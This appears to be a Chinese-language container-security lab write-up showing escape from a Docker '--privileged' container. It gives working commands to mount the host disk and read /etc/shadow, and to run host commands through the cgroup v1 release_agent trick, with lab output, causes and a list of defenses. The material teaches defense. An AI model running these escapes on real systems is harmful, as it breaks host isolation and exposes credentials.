# 场景 1：`--privileged` 特权容器逃逸

## 原理说明

`docker run --privileged` 几乎关闭了容器的全部安全隔离，是最经典、也最危险的逃逸入口。一个特权容器相比默认容器会得到：

- **完整的 Linux capabilities**（包含 `CAP_SYS_ADMIN`、`CAP_SYS_MODULE` 等）；
- **关闭 seccomp 过滤**（`Seccomp: 0`，所有系统调用放行）；
- **关闭 device cgroup 限制**，容器 `/dev` 下能看到并操作**宿主的所有块设备**（如 `/dev/vda`）；
- AppArmor/SELinux 也不再对它生效。

有了这些，容器里的 root 和宿主的 root 几乎没有区别。本场景演示两条独立的逃逸路径。

### 1A：直接挂载宿主根磁盘

既然容器能看到宿主块设备 `/dev/vda`，直接把它 `mount` 到容器内某个目录，就能完整读写宿主文件系统——拿密码哈希、写 SSH 公钥、改 crontab、放后门都可以。

### 1B：cgroup v1 `release_agent` 在宿主执行命令

`CAP_SYS_ADMIN` 允许容器挂载 cgroup 文件系统。cgroup v1 有个 `release_agent` 机制：当一个 cgroup 里最后一个进程退出、且 `notify_on_release=1` 时，**内核会以宿主的身份**执行 `release_agent` 指定的程序。把这个程序指向「容器 rootfs 在宿主上的真实路径（overlay 的 upperdir）里的一个脚本」，再触发 release，脚本就在宿主上跑起来了。这条路径不需要动宿主块设备，只依赖 `CAP_SYS_ADMIN` + cgroup v1。

## 触发命令

```bash
sudo ./run.sh
```

脚本核心等价于：

```bash
# 1A：挂宿主磁盘
docker run --rm --privileged alpine:latest sh -c '
  mkdir -p /mnt/host
  mount -t ext4 /dev/vda /mnt/host      # 宿主根磁盘直接挂进来
  cat /mnt/host/etc/shadow              # 读宿主敏感文件
'

# 1B：release_agent 在宿主执行命令（要点）
docker run --rm --privileged alpine:latest sh -c '
  mount -t cgroup -o rdma cgroup /tmp/cg && mkdir /tmp/cg/x
  echo 1 > /tmp/cg/x/notify_on_release
  host=$(grep " / .*upperdir" /proc/self/mountinfo | sed "s/.*upperdir=\([^,]*\).*/\1/")
  echo "$host/cmd" > /tmp/cg/release_agent     # 指向宿主可见的脚本
  printf "#!/bin/sh\n<要在宿主执行的命令>\n" > /cmd && chmod +x /cmd
  sh -c "echo \$\$ > /tmp/cg/x/cgroup.procs"   # 触发
'
```

## 观察到的逃逸效果

在本实验机（内核 6.18、Docker 29.10.2、cgroup v1、宿主根 `/dev/vda` ext4）上实跑的真实输出：

```
=== 场景1A：特权容器挂载宿主根磁盘 (/dev/vda, ext4) ===
[容器内] 能直接看到宿主块设备（--privileged 关掉了 device cgroup 限制）：
brw-------    1 root     root      254,   0 Dec 29 10:00 /dev/vda
[容器内] 已把宿主根磁盘挂到 /mnt/host，读取宿主标记文件：
HOST-SECRET-1798538446-15222                 ← 容器读到了只存在于宿主 /root 的文件
=== 宿主侧验证（1A） ===
[+] 宿主上出现了容器写入的文件： escaped-via-privileged-mount-1798538446

=== 场景1B：特权容器 cgroup v1 release_agent 在宿主执行命令 ===
[容器内] 容器 rootfs 的宿主路径：/var/lib/docker/.../snapshots/40/fs
=== 宿主侧验证（1B） ===
[+] release_agent 以宿主身份执行成功： release_agent-exec-on-vm-1798538447
```

`host_proof.txt` 只写在宿主 `/root/` 下、从未进过镜像，容器却能读到它、并反向往宿主写文件 / 以宿主身份执行命令——隔离边界已被完全突破。

## 为什么会这样

- `--privileged` 的设计初衷是跑「需要操作硬件/内核的系统级容器」（如某些 CI、嵌套虚拟化），它**主动放弃了容器的安全模型**，官方文档也明确警告其危险性。
- 容器与宿主**共享同一个内核**。一旦容器能执行特权操作（挂设备、挂 cgroup、加载模块），它操作的就是宿主内核，隔离自然失效。
- `release_agent` 之所以能逃逸，根因是它由**宿主内核在宿主命名空间**里执行，而容器又有权写 `release_agent` 文件并知道自己 rootfs 的宿主路径。

## 如何防御

1. **永远不要用 `--privileged`**，除非你完全清楚后果。绝大多数"需要特权"的需求其实只要精确授予个别 capability 或设备。
2. 用 `--cap-drop=ALL` 起步，再按需 `--cap-add` 最小集合；不要加 `CAP_SYS_ADMIN`。
3. 保持默认 **seccomp** 与 **AppArmor/SELinux** 开启（别用 `--security-opt seccomp=unconfined`）。
4. 尽量用 **cgroup v2**（新发行版默认），v2 没有 `release_agent` 这一利用面。
5. 启用 **user namespace remap**（`userns-remap`），让容器 root 映射成宿主非 root。
6. 用准入控制（Kubernetes Pod Security Standards 的 `restricted`、OPA/Gatekeeper、Kyverno）**在编排层禁止** privileged Pod。
7. 运行时监控：对容器内 `mount`、写 `release_agent`、访问 `/dev/vd*` 等行为告警（Falco 等）。

## 清理

```bash
sudo ../../scripts/cleanup.sh
```
